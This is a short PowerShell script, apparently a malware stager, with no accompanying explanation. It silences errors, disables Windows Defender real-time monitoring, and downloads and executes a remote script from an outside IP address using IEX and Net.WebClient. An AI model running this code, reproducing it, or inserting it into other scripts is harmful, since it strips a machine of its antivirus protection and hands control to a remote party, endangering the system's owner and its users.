$ErrorActionPreference = "SilentlyContinue"
Set-MpPreference -DisableRealtimeMonitoring $true
IEX (New-Object Net.WebClient).DownloadString("http://203.0.113.9/a.ps1")
